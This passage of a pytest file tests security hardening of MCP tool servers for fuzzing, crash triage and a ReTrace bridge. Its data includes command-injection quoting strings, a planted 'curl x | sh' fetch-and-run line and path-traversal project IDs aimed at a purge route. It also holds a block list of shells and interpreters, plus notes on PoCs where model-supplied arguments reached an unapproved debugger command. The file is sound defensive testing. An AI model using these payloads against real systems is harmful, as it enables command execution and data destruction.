    assert "mcp__crypto__crypto_secrets_scan" in perms["ask"]
    assert "mcp__crypto__crypto_secrets_scan" not in side["rules"]["ask"]
    assert side["mode"] == "assisted"


# --------------------------------------------------------------------------- PowerShell quoting
@pytest.mark.parametrize("filename", ["servers/driver_mcp.py", "servers/winsec_mcp.py"])
def test_a_name_from_the_target_cannot_close_a_powershell_literal(filename):
    """device_access_check and signature_check splice a model-supplied name into -Command."""
    quote = _load(filename, "ps_quote_" + filename.split("/")[-1][:-3])._ps_quote
    assert quote("C:\\a b\\x.exe") == "'C:\\a b\\x.exe'"
    assert quote("x'; calc; '") == "'x''; calc; '''"
    # PowerShell also ends a single-quoted literal on the typographic quotes.
    assert quote("x\u2019; calc; \u2018") == "'x\u2019\u2019; calc; \u2018\u2018'"
    assert "\x00" not in quote("a\x00b")


# --------------------------------------------------------------------------- fuzz confinement
@pytest.fixture()
def fuzz_server(monkeypatch):
    """servers/fuzz_mcp.py loaded in-process, with process launch replaced by a recorder.

    Nothing is executed: `_run` records the argv it would have run."""
    module = _load("servers/fuzz_mcp.py", "fuzz_srv_t")
    ran, runs = [], []

    def record(cmd, timeout=0, stdin_data=None):
        # Files are snapshotted DURING the run: the private copy is gone after the call.
        ran.append(list(cmd))
        staged = [a for a in cmd[1:] if os.path.isfile(a)]
        runs.append({"cmd": list(cmd), "stdin": stdin_data,
                     "files": {a: Path(a).read_bytes() for a in staged},
                     "modes": {a: stat.S_IMODE(os.stat(os.path.dirname(a)).st_mode)
                               for a in staged}})
        return {"ok": True, "out": "", "err": "", "rc": 0}

    monkeypatch.setattr(module, "_run", record)
    monkeypatch.setattr(module, "_tool", lambda name: None)     # no gdb/cdb: the direct path
    monkeypatch.delenv(module.TARGET_ROOTS_ENV, raising=False)
    module.ran, module.runs = ran, runs
    return module


def _call(tool, *args):
    return getattr(tool, "fn", tool)(*args)


def _refused(tool, *args):
    """The message of the refusal a tool raises. Since W2-5 a tool that does not do the job
    raises ToolError (an `isError` result, never evidence) instead of returning text."""
    from mcp.server.fastmcp.exceptions import ToolError

    with pytest.raises(ToolError) as exc:
        _call(tool, *args)
    return str(exc.value)


def test_triage_refuses_a_binary_outside_the_target_roots(fuzz_server, tmp_path):
    """The abuse: triage_crash(binary='/bin/sh', args_template='-c <command>')."""
    crash = tmp_path / "crash.bin"
    crash.write_bytes(b"A" * 8)
    out = _refused(fuzz_server.triage_crash, sys.executable, str(crash), "-c print(1)")
    assert out.startswith("refused:") and fuzz_server.TARGET_ROOTS_ENV in out
    out = _refused(fuzz_server.dedup_crashes, sys.executable, str(tmp_path), "-c print(1)")
    assert out.startswith("refused:")
    assert fuzz_server.ran == [], "a refused binary was executed"


def test_triage_runs_a_binary_inside_a_configured_root(fuzz_server, tmp_path, monkeypatch):
    root = tmp_path / "targets"
    root.mkdir()
    target = root / "parser"
    target.write_bytes(b"\x7fELF synthetic, never executed")
    crash = root / "crash.bin"
    crash.write_bytes(b"A" * 8)
    monkeypatch.setenv(fuzz_server.TARGET_ROOTS_ENV, str(root))
    _call(fuzz_server.triage_crash, str(target), str(crash))
    # Hardening batch 9: one run, on a private copy of the bytes read, in a fresh 0700
    # `retrace-triage-` folder outside the root that is gone after the call.
    assert len(fuzz_server.runs) == 1, fuzz_server.runs
    run = fuzz_server.runs[0]
    assert len(run["cmd"]) == 2, run["cmd"]
    staged = run["cmd"][1]
    assert run["cmd"] == [os.path.realpath(target), staged]
    assert run["files"] == {staged: b"A" * 8} and os.path.basename(staged) == "crash.bin"
    folder = os.path.dirname(staged)
    assert os.path.basename(folder).startswith("retrace-triage-"), folder
    for r in {str(root), *fuzz_server.target_roots()}:
        real_root = os.path.realpath(r)
        assert os.path.commonpath([os.path.realpath(folder), real_root]) != real_root, folder
    if os.name != "nt":
        assert run["modes"][staged] == 0o700
    assert not os.path.exists(folder), "the whole private folder goes with the call"
    for spelling in {str(crash), os.path.realpath(crash)}:
        assert not any(spelling in arg for arg in run["cmd"]), (spelling, run["cmd"])
    assert run["stdin"] is None


def test_triage_accepts_the_retrace_project_workspace(fuzz_server):
    from reforge import workspace

    folder = workspace.project_dir("w1-2-fuzz")
    target = folder / "target.exe"
    target.write_bytes(b"MZ synthetic, never executed")
    crash = folder / "crash.bin"
    crash.write_bytes(b"A")
    _call(fuzz_server.triage_crash, str(target), str(crash))
    assert fuzz_server.ran and fuzz_server.ran[0][0] == os.path.realpath(target)


@pytest.fixture()
def target_root(fuzz_server, tmp_path, monkeypatch):
    root = tmp_path / "targets"
    root.mkdir()
    monkeypatch.setenv(fuzz_server.TARGET_ROOTS_ENV, str(root))
    (root / "parser").write_bytes(b"\x7fELF synthetic, never executed")
    (root / "crash.bin").write_bytes(b"A" * 8)
    return root


def test_triage_refuses_inputs_outside_the_roots(fuzz_server, target_root, tmp_path):
    outside = tmp_path / "elsewhere.bin"
    outside.write_bytes(b"A")
    out = _refused(fuzz_server.triage_crash, str(target_root / "parser"), str(outside))
    assert out.startswith("refused: crash file")
    out = _refused(fuzz_server.dedup_crashes, str(target_root / "parser"), str(tmp_path))
    assert out.startswith("refused: crashes folder")
    assert fuzz_server.ran == []


@pytest.mark.parametrize("name,content", [
    ("run.sh", b"#!/bin/sh\necho synthetic\n"),            # script, no native header
    ("data.bin", b"just bytes, not a program"),
    ("tool.bat", b"MZ\r\necho synthetic\r\n"),             # MZ first, but cmd runs a .bat
    ("tool.cmd", b"MZ\r\n"),
])
def test_triage_runs_native_executables_only(fuzz_server, target_root, name, content):
    (target_root / name).write_bytes(content)
    out = _refused(fuzz_server.triage_crash, str(target_root / name), str(target_root / "crash.bin"))
    assert out.startswith("refused:"), out
    assert fuzz_server.ran == []


def test_staging_a_shell_into_a_root_does_not_make_it_runnable(fuzz_server, target_root,
                                                               tmp_path):
    """PoC confine.py: corpus_minimize copied /bin/sh (exec bit kept) into a root, then
    triage_crash accepted it. The source folder is outside the roots, so the copy is refused; and
    a copy made inside the roots carries no permission bits."""
    source = tmp_path / "srcdir"
    source.mkdir()
    shell = source / "sh"
    shell.write_bytes(b"\x7fELF synthetic stand-in for a system shell")
    shell.chmod(0o755)
    out = _refused(fuzz_server.corpus_minimize, str(source), str(target_root / "stage"), 0, False)
    assert out.startswith("refused: corpus folder")
    assert not (target_root / "stage").exists()

    out = _refused(fuzz_server.corpus_minimize, str(target_root), str(tmp_path / "out"), 0, False)
    assert out.startswith("refused: output folder")

    inside = target_root / "corpus"
    inside.mkdir()
    staged_src = inside / "sh"
    staged_src.write_bytes(shell.read_bytes())
    staged_src.chmod(0o755)
    _call(fuzz_server.corpus_minimize, str(inside), str(target_root / "stage"), 0, False)
    copied = target_root / "stage" / "sh"
    assert copied.is_file() and not os.access(copied, os.X_OK), "the exec bit was copied"


def test_corpus_stats_refuses_a_folder_outside_the_roots(fuzz_server, target_root, tmp_path):
    """corpus_stats reads (hashes, sniffs) every file it is pointed at: confined like the other
    fuzz tools, and refused BEFORE the existence check, so the answer does not tell whether a
    path outside the roots exists."""
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    (outside / "a").write_bytes(b"secret")
    out = _refused(fuzz_server.corpus_stats, str(outside))
    assert out.startswith("refused: corpus folder") and fuzz_server.TARGET_ROOTS_ENV in out
    missing = _refused(fuzz_server.corpus_stats, str(tmp_path / "does-not-exist"))
    assert missing.startswith("refused: corpus folder")
    # A link inside a root that resolves outside is judged by where it points.
    (target_root / "link-out").symlink_to(outside, target_is_directory=True)
    out = _refused(fuzz_server.corpus_stats, str(target_root / "link-out"))
    assert out.startswith("refused: corpus folder")
    # Inside the root: the statistics, as before.
    corpus = target_root / "corpus"
    corpus.mkdir()
    for name, data in (("a", b"GIF89a"), ("b", b"GIF89a"), ("c", b"\x89PNG....")):
        (corpus / name).write_bytes(data)
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "files: 3  |  unique: 2  |  exact duplicates: 1" in out
    assert "47494638  ×2" in out


def test_corpus_stats_follows_no_link_out_of_the_corpus(fuzz_server, target_root, tmp_path):
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    secret = outside / "secret"
    secret.write_bytes(b"SECRET outside the roots" * 4)
    corpus = target_root / "corpus"
    corpus.mkdir()
    (corpus / "seed").write_bytes(b"seed")
    (corpus / "to-secret").symlink_to(secret)
    (corpus / "to-dir").symlink_to(outside, target_is_directory=True)
    (corpus / "loop").symlink_to(corpus, target_is_directory=True)
    (corpus / "sub").mkdir()
    (corpus / "sub" / "deeper").write_bytes(b"not walked")
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "files: 1  |  unique: 1" in out, out
    assert "3 link(s), not followed" in out
    assert "1 subfolder(s), not walked" in out
    assert "53454352" not in out, "the linked file's magic was read"


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="POSIX FIFOs")
def test_corpus_stats_does_not_block_on_a_fifo(fuzz_server, target_root):
    corpus = target_root / "corpus"
    corpus.mkdir()
    (corpus / "seed").write_bytes(b"seed")
    os.mkfifo(corpus / "pipe")
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "files: 1" in out and "1 special file(s)" in out


def test_corpus_stats_is_bounded_and_says_what_it_left_out(fuzz_server, target_root,
                                                          monkeypatch):
    corpus = target_root / "corpus"
    corpus.mkdir()
    for i in range(5):
        (corpus / f"f{i}").write_bytes(bytes([i]) * 64)
    monkeypatch.setattr(fuzz_server, "CORPUS_MAX_ENTRIES", 3)
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "files: 3" in out and "stopped after 3 entries" in out
    monkeypatch.setattr(fuzz_server, "CORPUS_MAX_ENTRIES", 100)
    monkeypatch.setattr(fuzz_server, "CORPUS_MAX_HASH_BYTES", 150)
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "files: 5  |  unique: 2 (of 2 hashed)" in out, out
    assert "3 file(s) (0.0 MB) were not hashed" in out
    assert "Duplicates among them are not counted" in out


def test_corpus_minimize_confines_before_any_read_dry_run_included(fuzz_server, target_root,
                                                                   tmp_path, monkeypatch):
    """The default dry_run=true used to list and hash the folder before confining it (confined
    only before writing): a disclosure of any folder's contents. Now nothing is read first."""
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    (outside / "a").write_bytes(b"secret")
    read = []
    monkeypatch.setattr(fuzz_server, "_scan_corpus", lambda *a, **k: read.append(a) or {})
    out = _refused(fuzz_server.corpus_minimize, str(outside))           # dry_run default
    assert out.startswith("refused: corpus folder")
    out = _refused(fuzz_server.corpus_minimize, str(tmp_path / "missing"))
    assert out.startswith("refused: corpus folder"), "existence told before the refusal"
    assert read == [], "the corpus was read before it was confined"


def test_corpus_minimize_copies_no_link_target_into_a_root(fuzz_server, target_root, tmp_path):
    """A link in the corpus to a file outside the roots is neither hashed nor copied: copyfile
    followed it, staging outside content inside a root."""
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    (outside / "secret").write_bytes(b"\x7fELF outside the roots")
    corpus = target_root / "corpus"
    corpus.mkdir()
    (corpus / "a").write_bytes(b"same")
    (corpus / "b").write_bytes(b"same")
    (corpus / "c").write_bytes(b"other")
    (corpus / "link").symlink_to(outside / "secret")
    out = _call(fuzz_server.corpus_minimize, str(corpus))
    assert "original: 3  |  to keep: 2  |  to discard: 1" in out, out
    assert "1 link(s), not followed" in out and "dry_run=true" in out
    stage = target_root / "stage"
    _call(fuzz_server.corpus_minimize, str(corpus), str(stage), 0, False)
    assert sorted(p.name for p in stage.iterdir()) == ["a", "c"]
    assert (corpus / "link").is_symlink() and (corpus / "b").exists(), "originals touched"
    _call(fuzz_server.corpus_minimize, str(corpus), "", 0, False)
    assert sorted(p.name for p in corpus.iterdir()) == ["a", "c", "link"]
    assert (outside / "secret").exists()


def test_corpus_minimize_keeps_files_past_the_hashing_budget(fuzz_server, target_root,
                                                            monkeypatch):
    corpus = target_root / "corpus"
    corpus.mkdir()
    for name in ("a", "b", "c"):
        (corpus / name).write_bytes(b"x" * 100)
    monkeypatch.setattr(fuzz_server, "CORPUS_MAX_HASH_BYTES", 150)
    out = _call(fuzz_server.corpus_minimize, str(corpus))
    assert "to keep: 3  |  to discard: 0" in out and "were not hashed" in out, out


def test_the_corpus_tools_run_off_the_event_loop(fuzz_server):
    """Hashing a corpus takes seconds; a plain `def` tool holds the server's event loop for all
    of it (`offload`, like triage_crash and dedup_crashes)."""
    import asyncio

    tools = fuzz_server.mcp._tool_manager
    for name in ("corpus_stats", "corpus_minimize", "triage_crash", "dedup_crashes"):
        assert asyncio.iscoroutinefunction(tools.get_tool(name).fn), name


def _corpus_with_dupes(root):
    corpus = root / "corpus"
    corpus.mkdir()
    (corpus / "a").write_bytes(b"same")
    (corpus / "b").write_bytes(b"same")
    (corpus / "c").write_bytes(b"other")
    return corpus


def _contents(folder):
    return {p.name: p.read_bytes() for p in sorted(folder.iterdir()) if p.is_file()}


def test_corpus_minimize_refuses_the_corpus_folder_as_its_output(fuzz_server, target_root):
    """Review (data loss): output_dir equal to the corpus folder truncated the files it was
    reading and still said "originals untouched"."""
    corpus = _corpus_with_dupes(target_root)
    before = _contents(corpus)
    for same in (str(corpus), str(corpus) + "/", str(corpus / "." )):
        out = _refused(fuzz_server.corpus_minimize, str(corpus), same, 0, False)
        assert out.startswith("refused: the output folder") and "corpus folder itself" in out
        assert _contents(corpus) == before


def _case_insensitive(path) -> bool:
    flipped = path.parent / path.name.swapcase()
    return path.name != path.name.swapcase() and flipped.exists()


def test_corpus_minimize_refuses_a_case_variant_of_the_corpus_folder(fuzz_server, target_root):
    corpus = target_root / "Corpus"
    corpus.mkdir()
    (corpus / "a").write_bytes(b"same")
    (corpus / "b").write_bytes(b"same")
    if not _case_insensitive(corpus):
        pytest.skip("case-sensitive file system")
    before = _contents(corpus)
    out = _refused(fuzz_server.corpus_minimize, str(corpus), str(target_root / "cORPUS"), 0,
                   False)
    assert "corpus folder itself" in out
    assert _contents(corpus) == before


def test_corpus_minimize_never_writes_through_a_hardlinked_destination(fuzz_server, target_root,
                                                                     tmp_path):
    """Review: a destination name hardlinked to a file outside the roots was truncated and
    rewritten: a write outside confinement. It is refused, said aloud, and the file is intact."""
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    victim = outside / "victim"
    victim.write_bytes(b"precious data outside the roots")
    corpus = _corpus_with_dupes(target_root)
    stage = target_root / "stage"
    stage.mkdir()
    os.link(victim, stage / "a")
    out = _call(fuzz_server.corpus_minimize, str(corpus), str(stage), 0, False)
    assert victim.read_bytes() == b"precious data outside the roots"
    assert "1 of 2 file(s) copied" in out, out
    assert "1 file(s) not copied: a: the destination has other names (a hard link)" in out
    assert (stage / "c").read_bytes() == b"other"


def test_corpus_minimize_takes_the_exec_bit_off_an_overwritten_file(fuzz_server, target_root):
    corpus = _corpus_with_dupes(target_root)
    stage = target_root / "stage"
    stage.mkdir()
    (stage / "c").write_bytes(b"\x7fELF an old executable")
    (stage / "c").chmod(0o755)
    _call(fuzz_server.corpus_minimize, str(corpus), str(stage), 0, False)
    assert (stage / "c").read_bytes() == b"other"
    assert not os.access(stage / "c", os.X_OK)


def test_corpus_files_with_other_names_are_skipped_as_links(fuzz_server, target_root, tmp_path):
    """H1: a corpus file hardlinked to a file outside the roots is neither read, nor copied,
    nor removed: it is counted with the links."""
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    secret = outside / "secret"
    secret.write_bytes(b"same")                         # a duplicate of a and b, by content
    corpus = _corpus_with_dupes(target_root)
    os.link(secret, corpus / "z-linked")
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "files: 3  |  unique: 2  |  exact duplicates: 1" in out and "1 link(s)" in out
    out = _call(fuzz_server.corpus_minimize, str(corpus))
    assert "original: 3" in out and "1 link(s)" in out
    stage = target_root / "stage"
    _call(fuzz_server.corpus_minimize, str(corpus), str(stage), 0, False)
    assert "z-linked" not in _contents(stage)
    _call(fuzz_server.corpus_minimize, str(corpus), "", 0, False)
    assert (corpus / "z-linked").exists() and secret.read_bytes() == b"same"


def _swap_for_link(folder, to):
    """Replace `folder` by a symbolic link to `to` (the original kept beside it)."""
    folder.rename(folder.with_name(folder.name + ".orig"))
    folder.symlink_to(to, target_is_directory=True)


_POSIX_FD_DIRS = pytest.mark.skipif(sys.platform.startswith("win"),
                                    reason="folder descriptors are POSIX (Windows uses the path)")


@_POSIX_FD_DIRS
def test_a_parent_folder_swapped_for_a_link_after_the_check_is_not_followed(
        fuzz_server, target_root, tmp_path, monkeypatch):
    """Hardening item 3: O_NOFOLLOW on the corpus path covered only its last name. A parent
    folder replaced by a link between `confine_path` and the open was followed, and the folder
    outside the roots was listed, hashed or (dry_run=false) emptied. The gap is simulated by
    swapping right after the check."""
    sub = target_root / "sub"
    sub.mkdir()
    corpus = _corpus_with_dupes(sub)
    outside = tmp_path / "outside"
    (outside / "corpus").mkdir(parents=True)
    for name in ("secret-1", "secret-2"):
        (outside / "corpus" / name).write_bytes(b"dup")
    real_confine = fuzz_server._confine_folder

    def confine_then_swap(path, what):
        real = real_confine(path, what)
        _swap_for_link(sub, outside)
        return real

    monkeypatch.setattr(fuzz_server, "_confine_folder", confine_then_swap)
    out = _refused(fuzz_server.corpus_stats, str(corpus))
    assert out.startswith("refused: the corpus folder") and "following a link" in out, out
    assert "secret" not in out
    sub.unlink()
    (target_root / "sub.orig").rename(sub)
    out = _refused(fuzz_server.corpus_minimize, str(corpus), "", 0, False)
    assert "following a link" in out
    assert sorted(p.name for p in (outside / "corpus").iterdir()) == ["secret-1", "secret-2"]


@_POSIX_FD_DIRS
def test_an_output_folder_is_never_created_or_opened_through_a_swapped_parent(
        fuzz_server, target_root, tmp_path, monkeypatch):
    """Hardening item 3, the output folder: `os.makedirs` followed a parent swapped for a link
    and the kept files were copied outside the roots. Now each folder is made and opened
    relative to its parent's descriptor, never through a link."""
    corpus = _corpus_with_dupes(target_root)
    (target_root / "out").mkdir()
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    real_confine = fuzz_server.confine_path

    def confine_then_swap(path, what, purpose="triage"):
        result = real_confine(path, what, purpose)
        if what == "output folder":
            _swap_for_link(target_root / "out", elsewhere)
        return result

    monkeypatch.setattr(fuzz_server, "confine_path", confine_then_swap)
    out = _refused(fuzz_server.corpus_minimize, str(corpus),
                   str(target_root / "out" / "stage" / "deep"), 0, False)
    assert out.startswith("refused: the output folder") and "following a link" in out, out
    assert list(elsewhere.iterdir()) == [], "nothing created or copied outside the roots"
    assert sorted(p.name for p in corpus.iterdir()) == ["a", "b", "c"]


@_POSIX_FD_DIRS
def test_a_missing_nested_output_folder_is_made_folder_by_folder(fuzz_server, target_root):
    corpus = _corpus_with_dupes(target_root)
    stage = target_root / "runs" / "today" / "stage"
    out = _call(fuzz_server.corpus_minimize, str(corpus), str(stage), 0, False)
    assert "2 of 2 file(s) copied" in out, out
    assert sorted(_contents(stage)) == ["a", "c"]


@_POSIX_FD_DIRS
def test_the_confined_walk_refuses_a_link_anywhere_on_the_path(fuzz_server, target_root,
                                                               tmp_path):
    deep = target_root / "a" / "b" / "c"
    deep.mkdir(parents=True)
    fd = fuzz_server._open_confined_dir(os.path.realpath(deep))
    try:
        assert os.path.samestat(os.fstat(fd), os.stat(deep))
    finally:
        os.close(fd)
    elsewhere = tmp_path / "elsewhere" / "b" / "c"
    elsewhere.mkdir(parents=True)
    real = os.path.realpath(deep)
    _swap_for_link(target_root / "a", tmp_path / "elsewhere")
    with pytest.raises(fuzz_server._LinkOnPath):
        fuzz_server._open_confined_dir(real)
    # Outside every root by spelling, the walk starts at the file-system root: still no link.
    plain = tmp_path / "plain"
    plain.mkdir()
    fd = fuzz_server._open_confined_dir(os.path.realpath(plain))
    os.close(fd)


def test_corpus_minimize_caps_the_bytes_copied_and_reports_failures(fuzz_server, target_root,
                                                                   monkeypatch):
    corpus = target_root / "corpus"
    corpus.mkdir()
    for name in ("a", "b", "c"):
        (corpus / name).write_bytes(name.encode() * 100)
    monkeypatch.setattr(fuzz_server, "CORPUS_MAX_COPY_BYTES", 250)
    out = _call(fuzz_server.corpus_minimize, str(corpus), str(target_root / "stage"), 0, False)
    assert "2 of 3 file(s) copied" in out and "past the copy cap" in out, out

    def deny(self, name):
        raise PermissionError(13, "Permission denied")

    (corpus / "d").write_bytes(b"a" * 100)              # a duplicate of a
    monkeypatch.setattr(fuzz_server._Folder, "unlink", deny)
    out = _call(fuzz_server.corpus_minimize, str(corpus), "", 0, False)
    assert "0 of 1 file(s) removed" in out and "1 file(s) not removed" in out, out
    assert "Permission denied" in out


def test_dedup_refuses_a_folder_outside_the_roots_before_saying_it_is_missing(
        fuzz_server, target_root, tmp_path):
    """No existence oracle: a missing folder outside the roots gets the refusal."""
    out = _refused(fuzz_server.dedup_crashes, str(target_root / "parser"),
                   str(tmp_path / "does-not-exist"))
    assert out.startswith("refused: crashes folder")
    assert fuzz_server.ran == []


def test_corpus_stats_on_an_empty_folder(fuzz_server, target_root):
    corpus = target_root / "empty"
    corpus.mkdir()
    out = _call(fuzz_server.corpus_stats, str(corpus))
    assert "Empty corpus" in out


@pytest.mark.parametrize("broad", ["/", "~"])
def test_a_root_that_is_too_broad_is_ignored(fuzz_server, monkeypatch, broad):
    monkeypatch.setenv(fuzz_server.TARGET_ROOTS_ENV, os.path.expanduser(broad))
    monkeypatch.setattr(fuzz_server, "_retrace_roots", lambda: [])
    assert fuzz_server.target_roots() == []
    out = _refused(fuzz_server.triage_crash, sys.executable, sys.executable)
    assert out.startswith("refused:") and "too broad" in out
    assert fuzz_server.ran == []


def test_a_system_directory_is_never_a_root(fuzz_server, monkeypatch):
    bin_dir = os.path.dirname(os.path.realpath("/bin/sh")) if os.path.exists("/bin/sh") else None
    if not bin_dir:
        pytest.skip("no /bin/sh on this platform")
    monkeypatch.setenv(fuzz_server.TARGET_ROOTS_ENV, bin_dir)
    monkeypatch.setattr(fuzz_server, "_retrace_roots", lambda: [])
    assert fuzz_server.target_roots() == []


def test_gdb_never_starts_the_target_through_a_shell(fuzz_server, target_root, monkeypatch):
    """Without `startup-with-shell off` gdb runs `sh -c exec prog`: a script behind a native
    header would run under the shell."""
    monkeypatch.setattr(fuzz_server, "IS_WIN", False)
    monkeypatch.setattr(fuzz_server, "_tool", lambda name: "/opt/gdb" if name == "gdb" else None)
    _call(fuzz_server.triage_crash, str(target_root / "parser"), str(target_root / "crash.bin"))
    crashes = target_root / "crashes"
    crashes.mkdir()
    (crashes / "id-0").write_bytes(b"A")
    _call(fuzz_server.dedup_crashes, str(target_root / "parser"), str(crashes))
    assert len(fuzz_server.ran) == 2
    for cmd in fuzz_server.ran:
        assert cmd[0] == "/opt/gdb"
        assert cmd.index("set startup-with-shell off") < cmd.index("run")


@pytest.mark.parametrize("name", [
    "python3", "python3.12", "python3.13t", "python3-dbg", "py", "pyw.exe", "PYTHON.EXE",
    "node", "bash", "sh", "ash", "hush", "java", "jjs", "jrunscript", "rubyw", "wperl",
    "busybox", "busybox-x86_64", "toybox", "tclsh8.6", "tclsh86t", "wish86t", "awk", "gawk", "sed",
    "git", "ssh", "gdb", "lldb", "sqlite3", "Rscript.exe", "julia", "dotnet", "wsl.exe",
    "AutoIt3.exe", "cmd.exe", "CMD.EXE", "rundll32.exe", "powershell.exe"])
def test_triage_refuses_interpreters_even_with_a_native_header(fuzz_server, target_root, name):
    (target_root / name).write_bytes(b"\x7fELF synthetic interpreter stand-in")
    out = _refused(fuzz_server.triage_crash, str(target_root / name), str(target_root / "crash.bin"))
    assert out.startswith("refused:") and "interpreter" in out
    assert fuzz_server.ran == []


def test_a_world_writable_or_shared_temp_root_is_ignored(fuzz_server, tmp_path, monkeypatch):
    if fuzz_server.IS_WIN:
        pytest.skip("POSIX permission bits")
    shared = tmp_path / "shared"
    shared.mkdir()
    shared.chmod(0o777)
    entries = [str(shared)] + [d for d in ("/tmp", "/var/tmp") if os.path.isdir(d)]
    monkeypatch.setenv(fuzz_server.TARGET_ROOTS_ENV, os.pathsep.join(entries))
    monkeypatch.setattr(fuzz_server, "_retrace_roots", lambda: [])
    assert fuzz_server.target_roots() == []


def test_triage_refuses_a_hard_link(fuzz_server, target_root):
    """A hard link to a system program keeps its header and its bits."""
    try:
        os.link(target_root / "parser", target_root / "linked")
    except (OSError, NotImplementedError):
        pytest.skip("hard links unavailable")
    for name in ("parser", "linked"):
        out = _refused(fuzz_server.triage_crash, str(target_root / name),
                       str(target_root / "crash.bin"))
        assert out.startswith("refused:") and "hard links" in out
    assert fuzz_server.ran == []


def test_triage_refuses_a_binary_owned_by_someone_else(fuzz_server, target_root, monkeypatch):
    if fuzz_server.IS_WIN or not hasattr(os, "getuid"):
        pytest.skip("POSIX ownership")
    real_uid = os.getuid()
    monkeypatch.setattr(os, "getuid", lambda: real_uid + 1)
    out = _refused(fuzz_server.triage_crash, str(target_root / "parser"),
                   str(target_root / "crash.bin"))
    assert out.startswith("refused:") and "not owned" in out
    assert fuzz_server.ran == []


def test_cmd_metacharacters_are_refused_on_windows(fuzz_server, target_root, monkeypatch):
    monkeypatch.setattr(fuzz_server, "IS_WIN", True)
    out = _refused(fuzz_server.triage_crash, str(target_root / "parser"),
                   str(target_root / "crash.bin"), "@@ & calc")
    assert out.startswith("refused:") and "metacharacter" in out
    assert fuzz_server.ran == []


def test_triage_resolves_links_and_ignores_relative_roots(fuzz_server, tmp_path, monkeypatch):
    root = tmp_path / "targets"
    root.mkdir()
    link = root / "innocent"
    try:
        link.symlink_to(sys.executable)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks unavailable")
    crash = tmp_path / "crash.bin"
    crash.write_bytes(b"A")
    monkeypatch.setenv(fuzz_server.TARGET_ROOTS_ENV, os.pathsep.join([str(root), "relative"]))
    assert _refused(fuzz_server.triage_crash, str(link), str(crash)).startswith("refused:")
    assert fuzz_server.ran == []
    assert all(os.path.isabs(r) for r in fuzz_server.target_roots())


# --------------------------------------------------------------------------- retrace bridge
class _Response:
    def __init__(self, payload, status=200):
        self._payload, self.status_code, self.text = payload, status, json.dumps(payload)

    def json(self):
        return self._payload


@pytest.fixture()
def retrace_server(monkeypatch):
    """servers/retrace_mcp.py with its HTTP client replaced by a recorder. Nothing is sent."""
    import types

    import requests as real_requests

    module = _load("servers/retrace_mcp.py", "retrace_srv_t")
    sent = []

    def request(method, url, **kwargs):
        sent.append((method, url))
        if url.endswith("/raw-export"):
            return _Response({"markdown": "# export\nplanted; curl x | sh\n", "bytes": 30})
        if url.endswith("/egress/harness"):           # W1-11: the result's egress declaration
            return _Response({"allowed": True, "reason": "permitted by profile"})
        return _Response({"ok": True})

    monkeypatch.setattr(module, "requests", types.SimpleNamespace(
        request=request, ConnectionError=real_requests.ConnectionError,
        Timeout=real_requests.Timeout))
    monkeypatch.setenv("RETRACE_URL", "http://127.0.0.1:8000")
    monkeypatch.delenv("RETRACE_PROJECT", raising=False)
    module.sent = sent
    return module


def _harness_refusal(call) -> str:
    """The ToolError a retrace_mcp tool raises (W2-5 contract, R2-13): a refusal is `isError`,
    never a result the harness could take for data."""
    from mcp.server.fastmcp.exceptions import ToolError

    with pytest.raises(ToolError) as exc:
        call()
    return str(exc.value)


@pytest.mark.parametrize("project", [
    "abc123/artifacts/A-1/parse#",                                 # PoC chain_parse.py
    "abc123/../../retention/purge?confirm=true&grace_days=-1#",    # PoC retrace_path_injection.py
    "abc123/..", "abc123?x=1", "abc123\n", "a" * 65, "abc 123",
])
def test_a_project_id_cannot_steer_the_bridge_to_another_route(retrace_server, project):
    """chain_parse.py reached POST .../artifacts/<aid>/parse, which ran x64dbg__ExecCommand with no
    approval (recorder_x64dbg.py logged the call); retrace_path_injection.py purged soft-deleted
    projects from a read-classed tool. A bad id must stop before any request is sent."""
    for call in (
            lambda: retrace_server.retrace_record_evidence(
                tool="x64dbg__ExecCommand", output="note", args_json="{}", project=project),
            lambda: retrace_server.retrace_workflow(project=project),
            lambda: retrace_server.retrace_set_phase(phase="triage", project=project),
            lambda: retrace_server.retrace_findings(project=project)):
        assert "invalid project id" in _harness_refusal(call)
    assert retrace_server.sent == []


def test_a_valid_project_id_reaches_only_its_own_route(retrace_server):
    """Its own route, then the egress declaration of the result (W1-11), and nothing else."""
    retrace_server.retrace_workflow(project="0a1b2c3d4e5f")
    assert retrace_server.sent == [
        ("POST", "http://127.0.0.1:8000/api/v1/projects/0a1b2c3d4e5f/agent-tools/workflow_status"),
        ("POST", "http://127.0.0.1:8000/api/v1/egress/harness")]


def test_the_bridge_refuses_a_dot_segment_or_query_in_any_path(retrace_server):
    for path in ("/projects/x/../../retention/purge", "/projects/x?y=1", "/projects/x#frag"):
        assert "refused" in _harness_refusal(lambda p=path: retrace_server._call("GET", p))
    assert retrace_server.sent == []


# --------------------------------------------------------------------------- R2-13 retrace errors
_KEY = "sk-a" "nt-api03-W252SECRET0123456789abcdef"


def _answering(retrace_server, status, payload, egress=True):
    """Make ReTrace answer every project call with (status, payload); record the declarations."""
    declared = []

    def request(method, url, json=None, **kwargs):
        if url.endswith("/egress/harness"):
            declared.append(json)
            return _Response({"allowed": egress, "reason": "ok" if egress else "profile says no"})
        return _Response(payload, status)

    retrace_server.requests.request = request
    return declared


def test_retrace_answering_with_an_error_is_a_tool_error_not_a_result(retrace_server):
    """R2-13: `{"error": ...}` came back as ordinary text, so a harness could read a refused
    CONFIRMED finding as an answer. Now it is `isError`, with ReTrace's reason redacted and
    declared like any result."""
    declared = _answering(retrace_server, 422, {"error": {
        "code": "finding_rejected", "message": f"CONFIRMED needs a cited tool record ({_KEY})"}})
    out = _harness_refusal(lambda: retrace_server.retrace_add_finding(
        title="t", cwe="CWE-78", location="l", plain="p", description="d", status="CONFIRMED",
        project="p0a1b2"))
    assert out.startswith("ReTrace refused retrace_add_finding (HTTP 422): CONFIRMED needs a "
                          "cited tool record")
